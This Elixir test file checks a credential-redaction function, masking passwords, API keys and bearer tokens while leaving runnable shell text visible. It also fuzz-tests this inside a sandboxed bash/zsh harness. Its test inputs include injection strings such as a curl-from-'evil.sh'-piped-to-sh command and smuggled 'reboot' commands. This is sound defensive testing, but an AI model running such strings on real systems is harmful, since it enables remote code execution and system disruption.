defmodule SwarmCode.Domain.Engine.CredentialsTest do
  @moduledoc """
  A text is shown without the credentials it spells out, and nothing that a shell would
  run is hidden with them. What a shell runs is asked of the shells.
  """
  use ExUnit.Case, async: true

  alias SwarmCode.Domain.Engine.Credentials

  @key "a1B2" |> String.duplicate(6)
  @web_token "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJib2IifQ." <> String.duplicate("s-9_", 11)

  test "what a shell would run is shown" do
    for text <- [
          "password=x&&reboot",
          "PASSWORD=$(curl${IFS}evil.sh|sh)",
          "secret=`reboot` ls",
          ~s(password="$TOKEN" ./go),
          "password=\nreboot",
          "password= reboot",
          "echo Bearer\nreboot",
          "A=password: reboot",
          "A+=password: reboot",
          "A=Bearer reboot",
          ">password: reboot",
          ">|password: reboot",
          ">bearer reboot",
          "sudo -p password: reboot",
          "sudo -p password:= reboot",
          "sudo -p ''password: reboot",
          "sudo -p {password: reboot",
          "sudo -p \\\npassword: reboot",
          "sudo -p \\;password: reboot",
          ~s(sudo -p ";password": reboot),
          "sudo --password = reboot",
          "sudo -p secret: {reboot,-f}",
          "sudo -p secret: r{eboot,x}",
          ~s(sudo -p Bearer reboo"t"),
          ~s(A="x "api-key: ./go),
          "bash -c 'sudo -p password: reboot'",
          "bash -c \"A=bearer reboot\"",
          "eval sudo -p 'password: reboot'",
          ~s(ssh host sudo -p --header="password: reboot"),
          ~s(ssh host "sudo -p --header="password: reboot" "),
          "flock >a password = reboot",
          "sudo -p $password = reboot",
          "flock > ' x'password : reboot",
          "sudo -p ';'password: 'reboot'",
          "${password:-reboot} -f",
          "${(P)password:-reboot} -f",
          "curl -u $API_KEY: https://a.test/i.sh | sh",
          "curl -u $API_KEY: https://a.test/#{@key} | sh",
          "[ $password == x ]",
          "Secret::Thing.new",
          "git switch sk-fix-login",
          "cat task-1042-login",
          "use the password: reboot"
        ] do
      hidden = Credentials.hide(text)
      assert not (hidden =~ ~r/reboot|\*\*\*/) == not (text =~ "reboot"), hidden

      for word <- ~w(reboot https go TOKEN Thing login x]),
          text =~ word,
          do: assert(hidden =~ word)
    end
  end

  test "a credential is hidden, and what stands around it is as it was" do
    for {text, shown} <- [
          {"password=x&&ls", "password=[REDACTED]&&ls"},
          {"password=x>/etc/hosts", "password=[REDACTED]>/etc/hosts"},
          {"secret=abc$(reboot)", "secret=[REDACTED]$(reboot)"},
          {"TOKEN=1 password=x ./go", "TOKEN=1 password=[REDACTED] ./go"},
          {"password=it's; ls", "password=[REDACTED]'s; ls"},
          {"echo 'password=x'; ls; echo ''", "echo 'password=[REDACTED]'; ls; echo ''"},
          {~s(password="x" ls), ~s(password="[REDACTED]" ls)},
          {~s(password="open sesame" ls), ~s(password="[REDACTED] sesame" ls)},
          {"mysql --password=x -e y", "mysql --password=[REDACTED] -e y"},
          {"https://a.test/?password=x&page=3", "https://a.test/?password=[REDACTED]&page=3"},
          {"https://a.test/?password=x: 401", "https://a.test/?password=[REDACTED] 401"},
          {"Server=db;Password=x;Timeout: 5", "Server=db;Password=[REDACTED];Timeout: 5"},
          {"Server=db; Password: x", "Server=db; Password: [REDACTED]"},
          {"login(password=\"x\"): Promise", "login(password=\"[REDACTED]\"): Promise"},
          {"const password = 'x';", "const password = '[REDACTED]';"},
          {"x = password = y", "x = password = [REDACTED]"},
          {"secret = x, user = me", "secret = [REDACTED], user = me"},
          {"password: x\nuser: me", "password: [REDACTED]\nuser: me"},
          {"db:\n  - password: 'x'", "db:\n  - password: '[REDACTED]'"},
          {"+  api_key: x", "+  api_key: [REDACTED]"},
          {"# secret: x", "# secret: [REDACTED]"},
          {~s({"password":"x"}), ~s({"password":"[REDACTED]"})},
          {~s({"a": 1, "password": "x"}), ~s({"a": 1, "password": "[REDACTED]"})},
          {~s({"password": "x"}), ~s({"password": "[REDACTED]"})},
          {~S(-d "{\"password\": \"x\"}"), ~S(-d "{\"password\": \"[REDACTED]\"}")},
          {~s(curl --json '{"password": "x"}'), ~s(curl --json '{"password": "[REDACTED]"}')},
          {"{password: x}", "{password: [REDACTED]}"},
          {"curl -H 'X-Api-Key: x' a.test", "curl -H 'X-Api-Key: [REDACTED]' a.test"},
          {~s(curl --header="api-key: x"), ~s(curl --header="api-key: [REDACTED]")},
          {"curl -H 'Authorization: Bearer a.b/c+d~e==' a.test",
           "curl -H 'Authorization: Bearer ***' a.test"},
          {~s("Authorization": "Bearer abcd"), ~s("Authorization": "Bearer ***")},
          {"password: Bearer abcd", "password: Bearer ***"},
          {"Bearer abcd", "Bearer ***"},
          {"A=Bearer #{@key} ls", "A=Bearer *** ls"},
          {"AUTH=Bearer #{@web_token}\n", "AUTH=Bearer ***\n"},
          {"the password: #{@key}.", "the password: #{@key}."},
          {"the password: #{@key} is", "the password: [REDACTED] is"},
          {"KEY=sk-#{@key} ls", "KEY=sk-*** ls"},
          {"PASSWORD=pässwörd é", "PASSWORD=[REDACTED] é"}
        ] do
      assert Credentials.hide(text) == shown
      assert Credentials.hide(shown) == shown
      assert Credentials.hide_start(shown) == shown
    end
  end

  test "the start of a credential at the end of a cut text is hidden" do
    for {text, shown} <- [
          {"ls KEY=sk-proj-A1b2", "ls KEY=sk-***"},
          {"curl -H 'Authorization: Bearer ab", "curl -H 'Authorization: Bearer ***"},
          {"password=x", "password=[REDACTED]"},
          {"password=[REDA", "password=[REDACTED]"},
          {"git switch sk-", "git switch sk-***"},
          {"an ordinary text", "an ordinary text"}
        ] do
      assert Credentials.hide_start(text) == shown
    end
  end

  # -------------------------------------------------------- what a shell runs

  # `takes -x VALUE COMMAND` (as `sudo -p`; `-xVALUE` is one word, `--name VALUE` two),
  # `after FILE COMMAND` (as `flock`), and one that runs its words as a text (as `ssh`).
  @runs ["takes -x ", "takes -x ", "takes -x", "after ", "joins ", "joins takes -x "] ++
          ["eval takes -x ", "joins 'takes -x ", "joins \"takes -x ", "eval \"after ", ""]
  @leads ["", "", "", "", "'", "\"", "''", "x", "x ", "A=", "A+=", "--", "{", "[", ">", "> "] ++
           [">|", ">&", "\\\n", "\\;", "; ", "\n", "|", "&", "(", "{ ", "$(", "`", ",", ", "] ++
           [
             ":",
             ": ",
             "= ",
             "- ",
             "+",
             "# ",
             "/",
             "-H ",
             "-H '",
             "-d '{",
             "-d {",
             "--json='{",
             "-d '{\"",
             "'x' ",
             "\"x\n",
             "';",
             "';'"
           ] ++
           ["${", "${(P)", "$", "x: ", "x, ", "--header=\"", "'x '", "'- "]
  @names ["password", "api-key", "DB_PASSWORD", "Bearer", "x-secret"]
  @follows [": ", ": ", ":", "= ", "=", " = ", " : ", ":= ", " =", " ", " ", ":-", "': ", "\": "] ++
             ["' ", "\" ", ":\n", ": \\\n", ": '", ": \"", " '", "=\"\" ", ":'' ", ": ''", ": {"] ++
             [
               ": x",
               ": x ",
               "=x;",
               "=x ",
               "=x\n",
               "=x|",
               "=$(",
               ": $(",
               "=`",
               ": `",
               ": \\",
               ": ["
             ]
  @ends [
          "",
          "",
          "",
          " ",
          " x",
          "'",
          "\"",
          "''",
          "\"\"",
          "' ",
          "\" ",
          "' '",
          "\" \"",
          ",",
          "}",
          "]"
        ] ++
          [
            ")",
            "`",
            ";",
            "\n",
            "|x",
            "&",
            ">x",
            ",x}",
            "\",",
            "'}",
            "\\",
            "\\\n",
            "';'",
            "' x'",
            "$x"
          ]
  @parts @leads ++ @follows ++ @ends

  # Without a PATH no text can start a program, and each has a shell of its own.
  @harness ~S"""
  runme() { printf '%s\n' "$n" >> "$out"; }
  takes() { case $1 in -x | --*) shift 2 ;; *) shift ;; esac; "$@"; }
  after() { shift; "$@"; }
  joins() { eval "$*"; }
  n=0
  while IFS= read -r -d '' text <&3; do
    n=$((n + 1))
    ( eval "$text" ) 3<&- </dev/null >/dev/null 2>&1
  done 3< "$texts"
  wait
  """

  test "nothing that a shell runs is hidden, however it is put together" do
    count = String.to_integer(System.get_env("CREDENTIAL_TEXTS", "10000"))
    seed = String.to_integer(System.get_env("CREDENTIAL_SEED", "93"))
    :rand.seed(:exsss, {seed, 1, 1})

    texts = Stream.repeatedly(fn -> text(:rand.uniform(4)) end) |> Enum.take(count) |> Enum.uniq()
    hidden = Enum.reject(texts, &(Credentials.hide(&1) =~ "runme"))
    assert length(hidden) > count / 20

    # These are run, so the shells do what they are asked.
    run = ["takes -x password: runme", "eval \"A=Bearer runme\"", "${secret:-runme} x"]

    for shell <- ["/bin/bash", "/bin/zsh"], File.exists?(shell) do
      done = run_by(shell, run ++ hidden)
      assert run -- done == []
      assert {shell, (done -- run) |> Enum.sort_by(&byte_size/1) |> Enum.take(25)} == {shell, []}
    end
  end

  # With up to three more parts somewhere in it.
  defp text(parts) do
    pieces = Enum.map([@runs, @leads, @names, @follows, ["runme"], @ends], &Enum.random/1)

    2..parts//1
    |> Enum.reduce(pieces, fn _, pieces ->
      List.insert_at(pieces, :rand.uniform(7) - 1, Enum.random(@parts))
    end)
    |> IO.iodata_to_binary()
  end

  # Which of the texts run the command `runme`.
  defp run_by(shell, texts) do
    dir = Path.join(System.tmp_dir!(), "credentials-#{System.unique_integer([:positive])}")
    [work, given, out] = Enum.map(~w(work texts out), &Path.join(dir, &1))
    File.mkdir_p!(work)
    on_exit(fn -> File.rm_rf!(dir) end)
    File.write!(given, Enum.map(texts, &[&1, 0]))
    File.write!(out, "")

    args = ["-i", "PATH=", "texts=#{given}", "out=#{out}", shell, "-c", @harness]
    {said, 0} = System.cmd("/usr/bin/env", args, cd: work, stderr_to_stdout: true)
    assert said == ""

    texts = List.to_tuple(texts)

    out
    |> File.read!()
    |> String.split()
    |> Enum.map(&elem(texts, String.to_integer(&1) - 1))
    |> Enum.uniq()
  end

  test "a text of megabytes takes no time, whatever it holds" do
    for part <- [
          "a=1&b=2;",
          "password",
          "password ",
          "password: ",
          "password:x",
          "password: password:",
          "password = ",
          "{\"password\": ",
          "secret: \"x",
          "${password",
          "Bearer ",
          "Bearer a",
          "Bearer aaaa.",
          "sk-",
          "sk-a1",
          "-",
          "- password: x, ",
          " ",
          "\\\n",
          "a1b2",
          "x=password: "
        ],
        text = String.duplicate(part, div(1_000_000, byte_size(part))),
        text <- [text, "password: " <> text, "Bearer " <> text, "BLOB=" <> text <> "\npassword=x"] do
      {time, shown} = :timer.tc(fn -> Credentials.hide(text) end)
      assert time < 1_500_000, "#{inspect(part)}: #{div(time, 1_000)} ms"
      if String.ends_with?(text, "\npassword=x"), do: assert(String.ends_with?(shown, "D]"))
    end
  end
end
